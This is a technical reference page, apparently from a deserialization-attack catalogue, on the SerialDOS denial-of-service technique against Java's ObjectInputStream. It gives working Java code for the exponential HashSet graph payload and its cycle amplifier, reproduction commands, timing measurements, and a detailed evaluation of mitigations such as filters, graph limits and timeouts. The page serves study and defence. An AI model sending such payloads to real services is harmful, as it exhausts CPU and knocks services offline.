---
title: SerialDOS on Java
---

Identifier: `java/jdk/serialdos`

## Realization

On Java, the payload is the graph described in [SerialDOS](README.md#mechanism), built from collections of the standard library and written with `java.io.ObjectOutputStream`. Nothing else from the class path is needed. In the original by Coekaerts [[1]](#references), every collection is a `java.util.HashSet` and the width is 2.

The [requirements](README.md#requirements) are met as follows:

- **Many-to-many pattern**: [`ObjectOutputStream`](../../runtimes/java/jdk.md#how-deserialization-works) writes each collection once and refers back to it afterwards, so a payload of width 2 grows by about 57 bytes per level.
- **Child-recursive method**: the `hashCode()` of the node class. The `Set` and `List` contracts define the hash code from the contents, and the implementations in `java.util` compute it on every call by visiting the elements [[6]](#references) (see [Hashing and equality](../../runtimes/java/README.md#hashing-and-equality)).
- **Trampoline**: the `readObject` method of a hash-based collection, which puts every element (or key) into a hash table and so calls its `hashCode()` [[5]](#references) (see [Callbacks during reconstruction](../../runtimes/java/jdk.md#callbacks-during-reconstruction)).

`HashSet`, `LinkedHashSet`, `ArrayList`, `LinkedList`, `Vector` and `java.util.concurrent.CopyOnWriteArrayList` all work as nodes. `HashSet`, `LinkedHashSet`, `HashMap`, `LinkedHashMap`, `Hashtable` and `java.util.concurrent.ConcurrentHashMap` all work as the trampoline; with a map, the nodes are its keys.

Every pair of these node and trampoline classes deserializes and recurses on Java 8, 11, 17, 21 and 25. The choice matters for two reasons.

First, a [filter](../../runtimes/java/jdk.md#type-validation) sees different classes, so an attacker can pick a pair that a given allowlist admits:

- Every hash-based class except `ConcurrentHashMap` validates an array of `java.util.Map$Entry` in its `readObject`, and the filter checks that array against the pattern by its element type.
- `ArrayList`, `Vector` and `CopyOnWriteArrayList` make the filter check an array of `java.lang.Object`. `LinkedList` does not.
- `ConcurrentHashMap` brings `ConcurrentHashMap$Segment`, an array of it, and the classes of `java.util.concurrent.locks.ReentrantLock`, which its serialized form contains for compatibility.
- `Vector` writes its element array as an object, which doubles the nesting depth and the number of references the filter counts.

Second, the cost differs by a constant factor. When the nodes are hash-based, every nested `readObject` also hashes its own elements during rebuilding; when they are lists, only the trampoline at the root does. Counting every `hashCode()` call made while deserializing `HashSet` graphs of width 2 and depth 1 to 16 gave a total that doubles with each level, at about $9 \cdot 2^n$ calls for depth $n$. This is a constant factor more than the call tree of the root alone, which Dietrich et al. count as $5 \cdot 2^{n-1} - 2$ [[2]](#references).

A thread dump taken while the original payload is being deserialized shows the call path, with `AbstractSet.hashCode` repeated once per level:

```
java.util.AbstractSet.hashCode(AbstractSet.java:124)
...
java.util.AbstractSet.hashCode(AbstractSet.java:124)
java.util.HashMap.hash(HashMap.java:338)
java.util.HashMap.put(HashMap.java:618)
java.util.HashSet.readObject(HashSet.java:354)
...
java.io.ObjectInputStream.readObject(...)
```

### Building the payload

The payload can be built with the public methods of the collections and written with `ObjectOutputStream`. The following fragment builds a graph of `HashSet`s of width `width` and depth `depth`:

```java
Set<Object> root = new HashSet<>();
List<Set<Object>> parents = List.of(root);
for (int level = 0; level < depth; level++) {
    List<Set<Object>> nodes = new ArrayList<>();
    for (int i = 0; i < width; i++) {
        Set<Object> node = new HashSet<>();
        if (i > 0) node.add("marker" + i);  // unequal to its siblings
        nodes.add(node);
    }
    for (Set<Object> parent : parents) parent.addAll(nodes);
    parents = nodes;
}
new ObjectOutputStream(out).writeObject(root);
```

The graph is built from the root down, so that building it does not compute the exponential hash codes. Each set joins its parents while it holds at most its marker, and the levels below are added to it afterwards. The parents then keep it in a bucket chosen by its old hash code, which does not matter: the stream does not record buckets, and `readObject` hashes every element again.

The markers exist only because a set or a map keeps one of several equal elements. The sets of a level are equal while they are being built, and without the markers each parent would hold a single child. The original payload by Coekaerts [[1]](#references) is this loop for width 2: it adds the string `"foo"` to one of the two new sets for the same reason. Nodes whose parents are lists need no marker, since a list keeps equal elements; only the nodes directly under a hash-based collection do.

### Amplification with a cycle

The [cycle](README.md#amplification-with-a-cycle) of *Turtles all the way down* [[2]](#references) takes one more collection. It joins the root, holds the first level of the graph in place of the root, and finally holds itself:

```java
List<Object> self = new ArrayList<>();
root.add(self);
// ... build the levels as above, with List.of(self) as the first parents ...
self.add(self);
```

Rebuilding the root hashes `self`, every level of the resulting recursion hashes the whole graph, and the deserialization ends with `java.lang.StackOverflowError`.

The collection that contains itself must iterate the graph before itself. Lists and `LinkedHashSet` iterate in the order of insertion, so adding `self` last is enough. A hash-based `self` hashes the element it receives, so it has to receive itself right after the first level, while the sets below are still almost empty. With `HashSet`, the order depends on the hash codes: with width 2, depth 12 ended in `StackOverflowError` after 27 ms, without the amplification, while depth 14 and 16 were amplified.

## Reproduction

```bash
./dsdos java generate java/jdk/serialdos --param depth=100 --out serialdos.bin
./dsdos java test java/jdk/serialdos --param depth=26
./dsdos java test java/jdk/serialdos --param node=linkedlist --param trampoline=hashtable --param width=8 --param depth=9
./dsdos java test java/jdk/serialdos --param node=arraylist --param cycle=self --param width=3 --param depth=10
```

[dsdos for Java](../../../tools/java/README.md#parameters-of-javajdkserialdos) describes the parameters: `node`, `trampoline`, `width`, `depth`, `cycle` and `marker` choose the parts of the graph described above. `./dsdos java describe java/jdk/serialdos` lists the choices. Other JDK versions can be tested by building the image with another `JDK_VERSION`.

## Impact

Deserializing the payload keeps one thread busy computing hash codes. The time grows as $w^n$ for width $w$ and depth $n$, and memory use stays flat. Without a cycle, `readObject` neither throws nor returns for any practical size, and nothing is logged. With a cycle, it throws `StackOverflowError` after a time that the attacker chooses through the width and depth.

### Observed results

All results are from `test` on OpenJDK 21.0.13 (Temurin), in a container limited to one CPU (Intel Xeon @ 2.30 GHz) and 1 GiB of memory, with a heap limit of 512 MiB. The peak resident memory of the deserializing process stayed between 39 and 45 MiB in every run. Times are measured around `readObject`, without the start of the JVM.

The original shape, `HashSet` nodes and trampoline with width 2:

| depth | payload (bytes) | outcome | time (ms) |
|---:|---:|---|---:|
| 20 | 1,184 | completed | 134 |
| 22 | 1,298 | completed | 295 |
| 24 | 1,412 | completed | 889 |
| 26 | 1,526 | completed | 3,039 |
| 28 | 1,640 | completed | 11,761 |
| 30 | 1,754 | completed | 46,329 |
| 100 | 5,744 | timeout | > 120,000 |

Java 8u514, 11.0.33, 17.0.21 and 25.0.5 took between 2.7 and 3.1 seconds at depth 26 under the same conditions.

Other node classes, with a `HashSet` trampoline and width 2:

| node | depth 24 (ms) | depth 26 (ms) |
|---|---:|---:|
| `HashSet` | 872 | 3,176 |
| `LinkedHashSet` | 694 | 2,429 |
| `Vector` | 908 | 3,330 |
| `LinkedList` | 250 | 689 |
| `ArrayList` | 189 | 482 |
| `CopyOnWriteArrayList` | 182 | 463 |

With `HashSet` nodes, each trampoline other than `HashSet` (`LinkedHashSet`, `HashMap`, `LinkedHashMap`, `Hashtable` or `ConcurrentHashMap`) took between 888 and 912 ms at depth 24. At depth 26 they took between 3,090 and 3,201 ms. With `ArrayList` nodes and a `HashMap` trampoline, depth 28 took 1,565 ms and depth 30 took 6,239 ms.

Larger widths, with `HashSet` nodes and trampoline:

| width | depth | payload (bytes) | outcome | time (ms) |
|---:|---:|---:|---|---:|
| 4 | 12 | 1,865 | completed | 473 |
| 4 | 13 | 2,021 | completed | 1,596 |
| 8 | 8 | 3,581 | completed | 405 |
| 8 | 9 | 4,057 | completed | 2,429 |
| 16 | 6 | 8,465 | completed | 379 |
| 16 | 7 | 10,067 | completed | 4,418 |
| 16 | 8 | 11,669 | timeout | > 60,000 |

With a cycle (`cycle=self`), `HashSet` trampoline. Each pair of rows compares the same graph with and without the cycle:

| node | width | depth | cycle | payload (bytes) | outcome | time (ms) |
|---|---:|---:|---|---:|---|---:|
| `ArrayList` | 2 | 16 | none | 848 | completed | 87 |
| `ArrayList` | 2 | 16 | self | 870 | `StackOverflowError` | 6,617 |
| `LinkedHashSet` | 2 | 16 | none | 977 | completed | 41 |
| `LinkedHashSet` | 2 | 16 | self | 1,003 | `StackOverflowError` | 12,526 |
| `HashSet` | 2 | 16 | none | 939 | completed | 88 |
| `HashSet` | 2 | 16 | self | 965 | `StackOverflowError` | 16,753 |
| `ArrayList` | 3 | 10 | none | 950 | completed | 88 |
| `ArrayList` | 3 | 10 | self | 972 | `StackOverflowError` | 4,746 |

The amplification of width 3 and depth 10 was the same on the other versions: with the cycle, Java 8, 11, 17 and 25 took between 4.6 and 6.1 seconds; without it, between 64 and 89 ms.

## Mitigation

The measures are discussed in the order of the [technique's mitigation](README.md#mitigation). Not using `ObjectInputStream` on untrusted input is the only one that does not depend on the shape of the payload.

### Measures not available in the JDK

The standard library rules out three of the abstract measures. The `Set` and `List` contracts define the hash code from the contents, and the implementations neither cache it nor remember visited nodes. `HashSet`, `HashMap` and the other hash-based collections compare keys by equality, and their `readObject` methods cannot be changed by the application; `IdentityHashMap` compares by identity but is a different class with different semantics [[7]](#references). Serialization filters see one object at a time, with its class, array length, depth, reference count and stream size, so they cannot check the shape of the graph. An application can apply these measures only to its own classes, or by deserializing into its own types instead of the standard collections.

### Class allowlists

A class allowlist with [`ObjectInputFilter`](../../runtimes/java/jdk.md#type-validation) [[3]](#references) stops the payload only if it admits no pair of a node and a trampoline. The payload contains nothing but collections, the arrays they validate, and strings, which are not subject to class checks at all. Each of these three allowlists lets a payload through:

```
java.util.HashSet;java.util.Map$Entry;!*
java.util.Hashtable;java.util.LinkedList;java.util.Map$Entry;!*
java.util.HashMap;java.util.ArrayList;java.util.Map$Entry;java.lang.Object;!*
```

The first admits the original payload. The second admits `LinkedList` nodes under a `Hashtable` (679 ms at depth 26). The third admits `ArrayList` nodes under a `HashMap` (497 ms at depth 26).

Leaving out the array element types is not a defense either. Without `java.util.Map$Entry` or `java.lang.Object`, the same allowlists reject the payload, but they also reject every legitimate stream with those collections. The allowlist stops SerialDOS when it contains no hash-based set or map at all (`java.util.HashSet;!*` is rejected for the array it lacks, `!java.util.HashSet` for the set), or no collection whose hash code depends on its contents.

### Graph limits

Limits on depth and references (`maxdepth`, `maxrefs`) bound the work only together, and only when they are far lower than ordinary data needs. The filter sees a payload of depth $n$ as nested $n + 1$ levels deep (one more with a cycle, twice as deep with `Vector` nodes) and counts about $n w^2$ references for width $w$; for width 2, about five per level.

Each limit alone leaves the work unbounded:

- `maxdepth=10` rejected the original payload but admitted width 16 at depth 9, a 13 KB payload that did not finish within 20 seconds.
- `maxrefs=1000` admitted the original payload of depth 100, which did not finish within 20 seconds.

Combined limits bound the work to the largest graph that fits under both, multiplied by the cycle:

- `maxdepth=10;maxrefs=100` rejected width 8 at depth 9 within 72 ms. Width 3 at depth 8 passed and completed in 29 ms; with a cycle, `ArrayList` nodes of the same shape took 612 ms before `StackOverflowError`.
- `maxdepth=12;maxrefs=200` admitted `ArrayList` nodes of width 4 and depth 10, which completed in 86 ms without a cycle and did not finish within 60 seconds with one (1,452 bytes).
- `maxdepth=15;maxrefs=500` admitted width 3 at depth 13 with a cycle, which did not finish within 60 seconds.
- `maxdepth=10;maxrefs=10000` admitted width 16 at depth 9 even without a cycle, which did not finish within 20 seconds.

Only the first combination kept the cost below one second, and it rejects any stream nested deeper than ten levels or with more than a hundred objects and references. Limits have to be chosen per entry point, from the largest legitimate stream it receives, and checked with a cycle. Catching `StackOverflowError` does not help, because the error comes after the work.

A size limit (`maxbytes`) is weaker still. The payload is small, and the inner collections are hashed while the rest of the stream is still being read: with `maxbytes=1500`, the original payload of depth 28 was rejected only after about one second of computation.

An array limit (`maxarray`) adds nothing against SerialDOS. The arrays that the collections validate are sized from their number of elements, so they stay short.

Context-specific filters (`jdk.serialFilterFactory`, JEP 415 [[4]](#references)) make per-entry-point limits practical, because they let an application apply different allowlists and limits to different streams. A factory that merges `maxdepth=10;maxrefs=100` into every stream rejected width 8 at depth 9 and admitted depth 8 on Java 17, 21 and 25. Java 11 does not have the factory and ignored the property without a warning, so the same payload completed after 2,261 ms; on Java 8 and 11 a process-wide or per-stream filter is the only option.

### Time limits

A timeout on the deserializing thread does not stop the work. `AbstractSet.hashCode()` does not check for interruption: after `Future.get` timed out and `Future.cancel(true)` interrupted the worker, the worker kept running and used a full CPU core for the following five seconds. `Thread.stop()` stopped such a thread on Java 8, 11 and 17, but threw `UnsupportedOperationException` on Java 21 and 25 (see [Stopping a computation](../../runtimes/java/README.md#stopping-a-computation)).

Running the deserialization in a separate process that is killed after a time limit stops the work on every Java version. It costs a process start or a pool of worker processes, and the deserialized objects have to be passed back to the application in some other form.

Injecting interruption checks, as in *SecureObjectInputStream* [[2]](#references), makes a timeout effective inside the process, but only in the methods that receive the checks. Deserialization runs in a worker thread created by a dedicated thread factory. After a timeout the worker is interrupted. An AspectJ aspect woven into the standard library then throws an unchecked exception at the start of every `hashCode()` in `java.util` when the current thread is such a worker and has been interrupted. Weaving inserts the code of an aspect into existing classes. A reproduction on Java 21 wove the aspect `before(): execution(int java.util.*.hashCode())` into the classes of `java.util` with AspectJ 1.9.27 [[8]](#references) and loaded them with `--patch-module java.base=...`. It recognized the workers by a thread name set by their factory. Deserializations interrupted after two seconds gave the following results:

- With the original payload of depth 40 and without weaving, the worker used 2,996 ms of CPU in the three seconds after the interrupt.
- With weaving, it used 0 ms in the same period: the next `hashCode()` threw and the deserialization ended.
- In a thread not created by the factory, weaving made no difference: it used 2,987 ms. The guard skips threads outside the sandbox, so other code in the application is not affected.
- With weaving and a payload of depth 60, `ArrayList` nodes were stopped (0 ms), while `CopyOnWriteArrayList` nodes were not (2,991 ms). That class is in `java.util.concurrent`, which the pointcut `java.util.*` does not match.

The last case is the main limitation. The measure stops only the child-recursive methods that the pointcut names, and an attacker picks a node class outside it, including classes of third-party libraries on the class path. The pointcut has to cover every class with a content-based hash code that the filter admits. The measure also changes the bytecode of `java.base`, which needs `--patch-module` (or a modified runtime image) from Java 9 on and has to be repeated for every JDK update. The overhead was small in this reproduction (deserializing a depth-22 payload took 207 to 213 ms woven against 200 to 211 ms unwoven), while the paper measured up to 37% on the DaCapo benchmarks [[2]](#references).

## References

1. Wouter Coekaerts, *SerialDOS*, 2015: <https://gist.github.com/coekie/a27cc406fc9f3dc7a70d>
2. Jens Dietrich et al., *Evil Pickles: DoS Attacks Based on Object-Graph Engineering*, ECOOP 2017, sections 2 and 5: <https://doi.org/10.4230/LIPIcs.ECOOP.2017.10>
3. JEP 290, *Filter Incoming Serialization Data*: <https://openjdk.org/jeps/290>
4. JEP 415, *Context-Specific Deserialization Filters*: <https://openjdk.org/jeps/415>
5. `java.util.HashSet` source (OpenJDK): <https://github.com/openjdk/jdk/blob/master/src/java.base/share/classes/java/util/HashSet.java>
6. `java.util.AbstractSet` source (OpenJDK): <https://github.com/openjdk/jdk/blob/master/src/java.base/share/classes/java/util/AbstractSet.java>
7. `java.util.IdentityHashMap` (Java SE API): <https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/util/IdentityHashMap.html>
8. AspectJ: <https://eclipse.dev/aspectj/>
